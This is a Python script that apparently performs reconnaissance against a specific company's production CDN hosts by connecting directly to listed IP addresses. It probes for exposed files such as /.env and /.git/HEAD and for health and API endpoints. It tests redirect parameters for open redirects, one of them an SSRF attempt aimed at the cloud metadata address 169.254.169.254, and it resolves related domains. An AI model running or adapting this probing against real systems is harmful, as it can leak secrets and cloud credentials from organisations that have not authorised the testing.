import socket, ssl, time

def get(ip, host, path='/', t=3.0, mx=1200, want_body=False):
    try:
        s = socket.create_connection((ip, 443), timeout=t); s.settimeout(t)
        cs = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT); cs.check_hostname = False; cs.verify_mode = ssl.CERT_NONE
        s = cs.wrap_socket(s, server_hostname=host)
        s.sendall(('GET %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\nConnection: close\r\n\r\n' % (path, host)).encode())
        d = b''
        while len(d) < mx:
            try: x = s.recv(2048)
            except Exception: break
            if not x: break
            d += x
        s.close()
        head, _, body = d.partition(b'\r\n\r\n')
        hl = head.decode('latin1', 'replace').split('\r\n')
        st = (hl[0] if hl else '')[:40]
        loc = ''
        for h in hl[1:]:
            if h.lower().startswith('location:'): loc = h.split(':', 1)[1].strip()[:80]
        bt = body[:mx].decode('latin1', 'replace').replace('\r\n', ' ').replace('\n', ' ')
        return st, loc, bt
    except Exception as e:
        return 'ERR ' + type(e).__name__ + ' ' + str(e)[:40], '', ''

# 1) full 500 body from xexec-redirects
for name, ip in [('xexec-redirects', '52.48.213.89'), ('rg-xexec-redirects', '52.48.213.89')]:
    host = name + '.production.core.rg-cdn.net'
    st, loc, bt = get(ip, host, '/', mx=2500)
    print('X500', name, st, '|', bt[:900])

# 2) path probes
PATHS = ['/healthz', '/health', '/readyz', '/ready', '/status', '/version', '/metrics', '/robots.txt',
         '/favicon.ico', '/.env', '/.git/HEAD', '/openapi.json', '/docs', '/swagger', '/api', '/api/healthz',
         '/api/v1', '/v1', '/redirect', '/r', '/go', '/link', '/out', '/track', '/click', '/api/redirect',
         '/onboarding', '/onboarding/v1', '/api/onboarding/v1/healthz']
for name, ip in [('rg-onboarding', '52.209.44.247'), ('xexec-redirects', '52.48.213.89')]:
    host = name + '.production.core.rg-cdn.net'
    print('== paths', name)
    for p in PATHS:
        st, loc, bt = get(ip, host, p, mx=400)
        if ('404' in st and ('Not Found' in bt)) or (st == 'ERR'):
            continue
        print(' ', p, st, 'loc=' + loc, '|', bt[:120])

# 3) redirect params
host = 'xexec-redirects.production.core.rg-cdn.net'
for q in ['/?url=https://example.com', '/?redirect=https://example.com', '/?to=https://example.com',
          '/?target=https://example.com', '/?u=https://example.com', '/r?url=https://example.com',
          '/redirect?url=https://example.com', '/go?url=https://example.com', '/?url=//example.com',
          '/?url=http://169.254.169.254/latest/meta-data/']:
    st, loc, bt = get('52.48.213.89', host, q, mx=300)
    print('Q', q, '=>', st, 'loc=' + loc, '|', bt[:100])

# 4) DNS correlation
for n in ['onboarding.rewardgateway.net', 'onboarding.rewardgateway.com', 'xexec.com', 'www.xexec.com',
          'onealliancegem.co.uk', 'test-wellbeingcentre-upload.developers.rg-cdn.net',
          'monitoring.rewardgateway.net', 'monitoring.rewardgateway.com']:
    try:
        ips = sorted(set(x[4][0] for x in socket.getaddrinfo(n, None, socket.AF_INET)))
        print('D', n, ','.join(ips))
    except Exception as e:
        print('D', n, 'ERR', type(e).__name__)
print('DONE')
